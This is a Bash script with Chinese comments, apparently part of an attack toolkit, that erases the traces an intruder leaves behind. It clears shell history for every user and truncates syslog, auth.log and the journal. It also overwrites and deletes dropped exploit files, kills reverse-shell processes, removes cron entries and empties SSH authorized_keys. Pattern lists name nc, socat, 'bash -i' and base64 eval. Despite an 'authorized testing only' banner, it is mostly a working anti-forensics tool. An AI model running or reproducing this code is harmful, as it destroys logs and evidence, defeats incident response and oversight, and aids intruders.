#!/bin/bash
# ============================================================
# 主清理脚本 (Master Cleanup)
# 用途: 统一调用各类清理工具，清除操作痕迹
# 警告: 仅用于授权安全测试
# ============================================================

set -euo pipefail

# 脚本所在目录 (用于定位子脚本)
SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"

RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
CYAN='\033[0;36m'
NC='\033[0m'

log_info()  { echo -e "${GREEN}[+]${NC} $*"; }
log_warn()  { echo -e "${YELLOW}[!]${NC} $*"; }
log_error() { echo -e "${RED}[-]${NC} $*"; }
log_step()  { echo -e "${CYAN}[*]${NC} $*"; }

# 交互模式 (1=确认, 0=自动)
INTERACTIVE="${INTERACTIVE:-1}"

# ============================================================
# 确认函数
# ============================================================
confirm() {
    local msg="$1"
    if [ "$INTERACTIVE" = "0" ]; then
        return 0
    fi
    read -rp "$(echo -e "${YELLOW}[?]${NC} ${msg} [y/N] ")" answer
    case "$answer" in
        [Yy]|[Yy][Ee][Ss]) return 0 ;;
        *) return 1 ;;
    esac
}

# ============================================================
# 阶段1: Shell 历史清理
# ============================================================
phase_history() {
    log_step "=== 阶段1: Shell 历史清理 ==="

    local history_script="${SCRIPT_DIR}/anti-detect/history-clean.sh"
    if [ -f "$history_script" ] && [ -x "$history_script" ]; then
        log_info "调用 history-clean.sh..."
        bash "$history_script" auto 2>/dev/null || true
    else
        log_warn "history-clean.sh 不存在或不可执行，执行内联清理..."

        export HISTFILE=/dev/null
        export HISTSIZE=0
        export HISTFILESIZE=0
        history -c 2>/dev/null || true
        : > "$HOME/.bash_history" 2>/dev/null || true
        export SAVEHIST=0
        : > "$HOME/.zsh_history" 2>/dev/null || true

        for hist_file in /home/*/.bash_history /root/.bash_history; do
            [ -f "$hist_file" ] && : > "$hist_file" 2>/dev/null || true
        done

        log_info "内联历史清理完成"
    fi
}

# ============================================================
# 阶段2: 日志清理
# ============================================================
phase_logs() {
    log_step "=== 阶段2: 系统日志清理 ==="

    local log_script="${SCRIPT_DIR}/anti-detect/log-clean.sh"
    if [ -f "$log_script" ] && [ -x "$log_script" ]; then
        log_info "调用 log-clean.sh (非交互模式)..."
        INTERACTIVE=0 bash "$log_script" -y all 2>/dev/null || true
    else
        log_warn "log-clean.sh 不存在，执行内联清理..."

        local logs=(
            /var/log/syslog /var/log/messages
            /var/log/auth.log /var/log/secure
            /var/log/kern.log /var/log/daemon.log
        )
        for logfile in "${logs[@]}"; do
            [ -f "$logfile" ] && : > "$logfile" 2>/dev/null || true
        done

        journalctl --vacuum-size=1K 2>/dev/null || true
        log_info "内联日志清理完成"
    fi
}

# ============================================================
# 阶段3: 临时文件清理
# ============================================================
phase_temp_files() {
    log_step "=== 阶段3: 临时文件清理 ==="

    if confirm "清理临时文件 (/tmp, /dev/shm, /var/tmp)?"; then
        local patterns=(
            "/tmp/.chroot_escape_*"
            "/tmp/.hgfs_mount_*"
            "/tmp/.spoof_*"
            "/tmp/.qga_test_*"
            "/tmp/.escape"
            "/dev/shm/.mem_*"
            "/dev/shm/.dd_*"
            "/dev/shm/.perl_mem_*"
        )

        local cleaned=0
        for pattern in "${patterns[@]}"; do
            for f in $pattern; do
                if [ -e "$f" ]; then
                    if [ -f "$f" ]; then
                        local fsize
                        fsize=$(stat -c%s "$f" 2>/dev/null || echo 0)
                        if [ "$fsize" -gt 0 ] 2>/dev/null; then
                            dd if=/dev/urandom of="$f" bs=1 count="$fsize" 2>/dev/null || true
                        fi
                    fi
                    rm -rf "$f" 2>/dev/null || true
                    cleaned=$((cleaned + 1))
                fi
            done
        done

        find /tmp -name "*.c" -newer /tmp -mmin -60 -delete 2>/dev/null || true
        find /tmp -name ".mem_*" -newer /tmp -mmin -60 -delete 2>/dev/null || true

        if [ -d /dev/shm ]; then
            find /dev/shm -name ".mem_*" -o -name ".dd_*" -o -name ".perl_*" 2>/dev/null | while read -r f; do
                rm -f "$f" 2>/dev/null || true
                cleaned=$((cleaned + 1))
            done
        fi

        log_info "临时文件清理完成 (清理了 ${cleaned} 个项目)"
    fi
}

# ============================================================
# 阶段4: 进程清理
# ============================================================
phase_processes() {
    log_step "=== 阶段4: 相关进程清理 ==="

    echo ""
    echo "  可能需要清理的进程:"
    ps aux 2>/dev/null | grep -iE "socat|nc -l|netcat|reverse|shell|payload|exploit|escape" | grep -v grep || echo "  (未发现可疑进程)"

    if confirm "终止可疑的反弹 shell / 测试进程?"; then
        local kill_patterns=("socat" "nc -l" "ncat" "python.*socket" "perl.*socket" "bash -i")
        for pattern in "${kill_patterns[@]}"; do
            pgrep -f "$pattern" 2>/dev/null | while read -r pid; do
                local cmd
                cmd=$(ps -p "$pid" -o comm= 2>/dev/null) || cmd=""
                [ "$pid" = "$$" ] && continue
                log_info "终止进程: PID=${pid} (${cmd})"
                kill -9 "$pid" 2>/dev/null || true
            done
        done
    fi
}

# ============================================================
# 阶段5: Cron 清理
# ============================================================
phase_cron() {
    log_step "=== 阶段5: Cron 任务清理 ==="

    if confirm "检查并清理可疑 cron 任务?"; then
        if [ -r /etc/crontab ]; then
            local suspicious
            suspicious=$(grep -viE "^#|^$|^[A-Z]" /etc/crontab 2>/dev/null | grep -iE "curl|wget|nc |bash|python|perl|base64|eval" || true)
            if [ -n "$suspicious" ]; then
                warn "发现可疑 crontab 条目:"
                echo "$suspicious"
                if confirm "删除这些可疑条目?"; then
                    for pattern in "curl" "wget" "nc " "bash -i" "python.*socket" "base64.*eval"; do
                        sed -i "/${pattern}/d" /etc/crontab 2>/dev/null || true
                    done
                    log_info "已清理可疑 crontab 条目"
                fi
            else
                log_info "未发现可疑 crontab 条目"
            fi
        fi

        if [ -d /etc/cron.d ]; then
            for cron_file in /etc/cron.d/*; do
                [ -f "$cron_file" ] || continue
                local content
                content=$(grep -viE "^#|^$" "$cron_file" 2>/dev/null) || content=""
                [ -n "$content" ] && log_info "cron.d 条目 (${cron_file}):" && echo "$content"
            done
        fi
    fi
}

# ============================================================
# 阶段6: 清理临时用户和授权密钥
# ============================================================
phase_accounts() {
    log_step "=== 阶段6: 临时账户和密钥检查 ==="

    if confirm "检查并清理可能创建的临时账户?"; then
        log_info "检查最近修改的用户..."
        stat -c '%y %n' /etc/passwd /etc/shadow 2>/dev/null || true

        local keys_cleaned=0
        for keyfile in /root/.ssh/authorized_keys /home/*/.ssh/authorized_keys; do
            if [ -f "$keyfile" ] && [ -r "$keyfile" ]; then
                local key_count
                key_count=$(wc -l < "$keyfile" 2>/dev/null || echo 0)
                if [ "$key_count" -gt 0 ]; then
                    log_info "${keyfile}: ${key_count} 个密钥"
                    if confirm "清空 ${keyfile}?"; then
                        : > "$keyfile" 2>/dev/null || true
                        keys_cleaned=$((keys_cleaned + 1))
                    fi
                fi
            fi
        done
        log_info "已清理 ${keys_cleaned} 个 authorized_keys 文件"
    fi
}

# ============================================================
# 审计模式: 仅列出不删除
# ============================================================
audit_mode() {
    log_step "=== 审计模式: 列出所有痕迹 (不删除) ==="

    echo ""
    echo "  [审计] 历史文件:"
    find / -name "*_history" -o -name ".bash_eternal_history" -o -name "fish_history" 2>/dev/null | while read -r f; do
        local size
        size=$(stat -c%s "$f" 2>/dev/null || echo 0)
        [ "$size" -gt 0 ] && echo "  ${f} (${size} bytes)"
    done

    echo ""
    echo "  [审计] 临时文件:"
    find /tmp /dev/shm /var/tmp -name ".mem_*" -o -name ".dd_*" -o -name ".chroot_*" -o -name ".spoof_*" -o -name ".hgfs_*" -o -name ".qga_*" -o -name ".escape" 2>/dev/null | while read -r f; do
        echo "  ${f}"
    done

    echo ""
    echo "  [审计] 可疑进程:"
    ps aux 2>/dev/null | grep -iE "socat|nc |ncat|shell|reverse|exploit|escape" | grep -v grep || echo "  (无)"

    echo ""
    echo "  [审计] 最近登录:"
    last -20 2>/dev/null || echo "  (不可用)"
}

# ============================================================
# 主函数
# ============================================================
main() {
    echo ""
    echo "============================================"
    echo "  主清理脚本 (Master Cleanup)"
    echo "  仅用于授权安全测试"
    echo "============================================"
    echo ""

    if [ "${1:-}" = "-y" ] || [ "${1:-}" = "--yes" ]; then
        INTERACTIVE=0
        shift
    fi

    local mode="${1:-all}"

    case "$mode" in
        audit)
            audit_mode
            ;;
        all)
            if [ "$INTERACTIVE" = "1" ]; then
                if ! confirm "开始全面清理? 这将清除操作痕迹"; then
                    log_info "已取消"
                    exit 0
                fi
            fi

            phase_history
            echo ""
            phase_logs
            echo ""
            phase_temp_files
            echo ""
            phase_processes
            echo ""
            phase_cron
            echo ""
            phase_accounts
            ;;
        history)  phase_history ;;
        logs)     phase_logs ;;
        temp)     phase_temp_files ;;
        process)  phase_processes ;;
        cron)     phase_cron ;;
        accounts) phase_accounts ;;
        *)
            echo "用法: $0 [-y] [模式]"
            echo "  -y         - 非交互模式 (自动确认)"
            echo "  模式: all, audit, history, logs, temp, process, cron, accounts"
            exit 1
            ;;
    esac

    echo ""
    log_info "清理操作完成"
    echo ""
    echo "提示: 可使用 '$0 audit' 审计模式验证清理效果"
}

main "$@"
